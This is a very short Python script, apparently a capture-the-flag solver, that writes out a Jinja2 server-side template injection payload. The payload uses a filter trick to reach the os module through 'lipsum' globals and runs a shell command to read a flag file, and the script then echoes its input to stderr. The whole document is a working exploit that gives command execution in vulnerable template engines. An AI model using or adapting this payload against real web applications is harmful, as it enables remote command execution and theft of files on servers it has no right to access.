import sys
sys.stdout.write('{{ lipsum[" __globals__"|lstrip]["os"].popen("cat /flag-*.txt").read() }}\n'); sys.stdout.flush()
sys.stderr.write(sys.stdin.read())
